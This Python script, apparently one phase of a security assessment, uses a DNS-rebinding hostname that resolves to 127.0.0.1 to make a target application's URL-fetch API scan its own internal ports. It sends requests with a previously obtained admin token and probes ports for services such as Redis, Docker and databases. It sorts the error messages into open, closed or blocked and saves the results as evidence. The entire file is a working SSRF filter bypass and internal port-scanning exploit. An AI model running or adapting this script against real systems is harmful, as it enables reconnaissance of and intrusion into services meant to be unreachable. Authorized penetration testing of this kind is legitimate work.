#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase17: second-pass DNS-rebinding port oracle for inconclusive ports (parallel, 6 attempts)."""
import json, os, sys, time
from concurrent.futures import ThreadPoolExecutor
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
from bbr_client import send, jbody
P = "http://127.0.0.1:7897"
T = open(os.path.join(ROOT, "phase15", "admin_token.txt"), encoding="utf-8").read().strip()
HOST = "68f89c4b.7f000001.rbndr.us"
PORTS = [6379, 11211, 2375, 2376, 9200, 3001, 443, 8000, 5432, 3306, 25, 3002, 5001]
ATTEMPTS = 6
def probe(port):
    ev = []
    for i in range(ATTEMPTS):
        url = "http://%s:%d/" % (HOST, port)
        try:
            r = send("POST", "/api/caiji/xianyu", token=T, json_body={"url": url}, proxy=P, timeout=30)
            j = jbody(r, 500); ms = r.get("ms"); msg = (j or {}).get("msg") or ""
        except Exception as e:
            j = {"err": str(e)}; ms = -1; msg = str(e)
        if "不允许访问" in msg: cls = "blocked"
        elif "network timeout" in msg: cls = "timeout"
        elif "ECONNREFUSED" in msg: cls = "closed"
        elif "Parse Error" in msg or "failed, reason" in msg: cls = "non_http_open"
        elif "状态码" in msg: cls = "http_status"
        elif (j or {}).get("code") == 0: cls = "http_200"
        else: cls = "other"
        ev.append({"i": i, "ms": ms, "cls": cls, "msg": msg[:160]})
        print(port, i, ms, cls, msg[:120], flush=True)
        if cls in ("closed", "non_http_open", "http_status", "http_200"):
            break
        time.sleep(0.2)
    return {"port": port, "events": ev}
with ThreadPoolExecutor(max_workers=3) as ex:
    res = list(ex.map(probe, PORTS))
json.dump(res, open(os.path.join(HERE, "evidence", "p17_rebind_portscan2.json"), "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved")
